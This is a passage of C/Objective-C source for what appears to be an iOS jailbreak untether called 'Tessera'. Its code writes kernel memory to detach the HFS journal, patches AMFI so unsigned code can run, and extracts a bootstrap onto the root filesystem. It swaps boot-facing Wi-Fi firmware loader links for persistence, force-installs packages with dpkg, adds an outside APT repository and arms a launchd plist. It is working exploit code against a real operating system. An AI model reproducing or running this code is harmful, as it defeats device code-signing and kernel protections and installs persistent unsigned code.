    tf_mark("kexec", "pre");
    uint32_t ks = kslide_of(kb);
#if TESSERA_SEMI
    /* Semi build: tf_mount_upgrade already made the session rw and there are
       no journal commits, so neither the kexec trap nor the device writer is
       needed.  kx_init walks task->itk_space->is_table using armv7 offsets
       that are still unvalidated and faults in memcpy on a wild address
       (0xe9cd9202); skipping it also leaves g_kx_state=0 so every kx_call
       returns 0xffffffff and the shim is inert. */
    tf_mlog("phase kexec: skipped (semi: mount rw, no journal commits)");
#else
    r = kx_init(tp, kb);
    if (r != 0) return tf_fail(r, "kexec");
    r = tf_ensure_writer(tp, hfsmp, ks);
    if (r != 0) return tf_fail(r, "writer-open");
    tf_mlog("phase mount: rw with writer open");
#endif
    tf_mark("kexec", "post");

    /* Detach the structurally dead journal for this boot (report 156):
       end_transaction fails blockmapping through the journal-file VNOPs
       before any I/O, so every journal commit is doomed.  hfsmp->jnl = 0
       and MNT_JOURNALED cleared make every journal call in the HFS source
       take its `if (hfsmp->jnl)` no-journal branch, and hfs_start_transaction
       has a working no-journal path.  Commits below then go unjournaled. */
    tf_mark("journal", "pre");
    {
        uint32_t mf0 = 0, mf1 = 0;
        kvread32(tp, mp + 0x38, &mf0);
        int wj = kvwrite32(tp, hfsmp + 0x3bc, 0);
        int wf = kvwrite32(tp, mp + 0x38, mf0 & ~0x00800000u);
        uint32_t J1 = 0;
        kvread32(tp, hfsmp + 0x3bc, &J1);
        kvread32(tp, mp + 0x38, &mf1);
        char l[220];
        snprintf(l, sizeof l,
                 "journal detach: wjnl=%d wflag=%d jnl 0x%x->0x%x mnt_flag 0x%08x->0x%08x",
                 wj, wf, J, J1, mf0, mf1);
        tf_mlog(l);
        if (wj != 0 || wf != 0 || J1 >= 0x80000000u)
            return tf_fail(-8, "journal-detach");
    }
    tf_mark("journal", "post");

    /* The canary is the gate for all heavy rootfs work and must run BEFORE
       the shim and the journal probes (report 156): the shim may panic on
       an XN kernel heap and must not burn a landing first.  It creates a
       fresh transaction, fsyncs its data, commits, persists the dirty
       volume header, and leaves no invalid/abort/error state. */
    tf_mark("canary", "pre");
    unlink("/usr/.tessera-canary");
    r = tf_write_file("/usr/.tessera-canary", "tessera-canary\n", 15, 0644);
    {
        char l[120];
        snprintf(l, sizeof l, "canary write: rc=%d errno=%d", r, errno);
        tf_mlog(l);
    }
    if (r == 0) r = tf_commit(tp, hfsmp, ks, "canary", 1);
    if (r != 0) {
        /* Diagnostics only on canary failure: the shim is not trusted
           before the canary proves the volume accepts durable writes. */
        if (shim_init(tp, kb) != 0)
            tf_mlog("shim: unavailable (post-canary diagnostic)");
        if (g_shim_ok)
            tf_probe_journal(tp, ks, hfsmp, mp, "post-canary");
        journal_log(tp, hfsmp, "canary-fail");
        return tf_fail(r, "canary");
    }
    tf_mark("canary", "post");
    tf_mlog("phase canary: committed healthy");

    tf_mark("procyon-data", "pre");
    int ue0 = g_untar_errors, uf0 = g_untar_fsync_errors;
    g_untar_skip_danger = 1;
    g_untar_skip_boot_links = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_skip_danger = 0;
    g_untar_skip_boot_links = 0;
    tf_extract_log("procyon-data", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        !tf_validate_procyon_data()) {
        return tf_fail(-20, "procyon-data");
    }
    r = tf_commit(tp, hfsmp, ks, "procyon-data", 0);
    if (r != 0) return tf_fail(r, "procyon-data-commit");
    tf_mark("procyon-data", "post");
    tf_mlog("phase procyon-data: backing files committed; boot links untouched");

    /* Only now replace the two boot-facing links.  A failure before this
       point leaves the stock Wi-Fi firmware loader in place. */
    tf_mark("procyon-links", "pre");
#if TESSERA_SEMI
    /* The two boot-facing links are untether-only substitution: they are
       what procyon's boot chain uses.  A semi session never reboots, and
       WebContent's sandbox refuses the unlink needed to replace the stock
       /usr/libexec/wifiFirmwareLoaderLegacy file (extract reported rc=0 but
       one entry, errno EEXIST, and the phase aborted).  Skip them. */
    tf_mlog("phase procyon-links: skipped (semi: boot links are untether-only)");
    tf_mark("procyon-links", "post");
#else
    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    g_untar_only_boot_links = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_only_boot_links = 0;
    tf_extract_log("procyon-links", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        !tf_validate_procyon()) {
        return tf_fail(-21, "procyon-links");
    }
    r = tf_commit(tp, hfsmp, ks, "procyon-links", 0);
    if (r != 0) return tf_fail(r, "procyon-links-commit");
    tf_mark("procyon-links", "post");
    tf_mlog("phase procyon-links: untether boot links committed");
#endif

    tf_mark("bootstrap", "pre");
    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    r = extract_tgz(st.stage0, "/");
    tf_extract_log("bootstrap", r, ue0, uf0);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        access("/usr/bin/dpkg", X_OK) != 0) {
        return tf_fail(-22, "bootstrap");
    }
    r = tf_commit(tp, hfsmp, ks, "bootstrap", 0);
    if (r != 0) return tf_fail(r, "bootstrap-commit");
    tf_mark("bootstrap", "post");
    tf_mlog("phase bootstrap: committed");

    tf_mark("amfi", "pre");
    r = apply_amfi_patches(tp, kb);
    {
        char l[100];
        snprintf(l, sizeof l, "phase amfi: patch_errors=%d", r);
        tf_mlog(l);
    }
    if (r != 0) return tf_fail(-23, "amfi");
    tf_mark("amfi", "post");
    char *argv[TF_MAX_DEBS + 7];
    int ac = 0;
    argv[ac++] = "/usr/bin/dpkg";
    argv[ac++] = "-i";
    argv[ac++] = "--force-confdef";
    argv[ac++] = "--force-confold";
    argv[ac++] = "--force-depends";
    for (int i = 0; i < st.ndebs; i++) argv[ac++] = st.debs[i];
    argv[ac] = NULL;
    tf_mark("dpkg", "pre");
    tf_mlog("phase dpkg: installing APT and Breakfast packages");
    r = run(argv, "/var/mobile/Media/tessera-install.log");
    {
        char l[100];
        snprintf(l, sizeof l, "phase dpkg: exit=%d", r);
        tf_mlog(l);
    }
    if (r != 0) return tf_fail(r, "dpkg");
    tf_mark("dpkg", "post");
    tf_mark("packages", "pre");
    mkdir("/etc/apt", 0755);
    mkdir("/etc/apt/sources.list.d", 0755);
    static const char repo[] = "deb http://apps.nnx.fyi/repo/ ./\n";
    r = tf_write_file("/etc/apt/sources.list.d/breakfast.list", repo, sizeof repo - 1, 0644);
    if (r != 0 || access("/usr/bin/apt-get", X_OK) != 0 ||
        access("/Applications/Breakfast.app/Breakfast", X_OK) != 0) {
        return tf_fail(-24, "packages");
    }
    r = tf_commit(tp, hfsmp, ks, "packages", 0);
    if (r != 0) return tf_fail(r, "packages-commit");
    tf_mark("packages", "post");
    tf_mlog("phase packages: APT and Breakfast committed");

    /* Arm launchd only after every executable and package is in place. */
    tf_mark("activation", "pre");
    ue0 = g_untar_errors; uf0 = g_untar_fsync_errors;
    g_untar_only_danger = 1;
    r = extract_tgz(st.procyon, "/");
    g_untar_only_danger = 0;
    tf_extract_log("activation-plist", r, ue0, uf0);
    struct stat ds;
    memset(&ds, 0, sizeof ds);
    if (r == 0) r = chown("/var/db/com.apple.xpc.launchd/disabled.plist", 0, 0);
    if (r == 0) r = chmod("/var/db/com.apple.xpc.launchd/disabled.plist", 0644);
    int dfd = open("/var/db/com.apple.xpc.launchd/disabled.plist", O_RDONLY);
    if (r == 0 && dfd >= 0) r = fsync(dfd);
    if (dfd >= 0) close(dfd);
    if (r != 0 || g_untar_errors != ue0 || g_untar_fsync_errors != uf0 ||
        stat("/var/db/com.apple.xpc.launchd/disabled.plist", &ds) != 0 || ds.st_uid != 0) {
        return tf_fail(-25, "activation-plist");
    }
    unlink("/usr/.tessera-canary");
    r = tf_commit(tp, hfsmp, ks, "activation", 1);
    if (r != 0) return tf_fail(r, "activation-commit");
    tf_mark("activation", "post");
    tf_mlog("phase activation: launchd plist committed");

#if TESSERA_SEMI
    if (!tf_validate_procyon_data() || access("/usr/bin/apt-get", X_OK) != 0 ||
        access("/Applications/Breakfast.app/Breakfast", X_OK) != 0)
        return tf_fail(-26, "final-verify");
#else
    if (!tf_validate_procyon() || access("/usr/bin/apt-get", X_OK) != 0 ||
        access("/Applications/Breakfast.app/Breakfast", X_OK) != 0)
        return tf_fail(-26, "final-verify");
#endif
    vh_disk_log("complete");
    journal_log(tp, hfsmp, "complete");
    tf_mark("complete", "post");
#if TESSERA_SEMI
    tf_mlog("SEMI READY: session jailbroken (no reboot)");
    tf_mark("complete", "post");
    kx_term();
    return 0;
#else
    tf_mlog("phase complete: install durable; reboot RB_NOSYNC");
    tf_mark("reboot", "pre");
    kx_term();
    sleep(1);
    reboot(4);
    return tf_fail(-27, "reboot-returned");
#endif
}


/* ---- Stage 2: the untether has patched AMFI, so unsigned exec works.
   Download the bootstrap natively, install it with dpkg, point APT at the
   Breakfast repo. ------------------------------------------------------- */

static int tf_download(const char *url, const char *path)
{
    @autoreleasepool {
        NSURL *u = [NSURL URLWithString:[NSString stringWithUTF8String:url]];
        if (!u) return -1;
        NSData *d = [NSData dataWithContentsOfURL:u];
        if (!d || d.length < 16) return -2;
        int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
        if (fd < 0) return -3;
        const char *b = (const char *)d.bytes;
        size_t n = d.length, off = 0;
        while (off < n) { ssize_t w = write(fd, b + off, n - off); if (w <= 0) break; off += (size_t)w; }
        fsync(fd);
        close(fd);
        return (int)d.length;
    }
}

__attribute__((visibility("default")))
void phys_log(const char *m) { (void)m; }
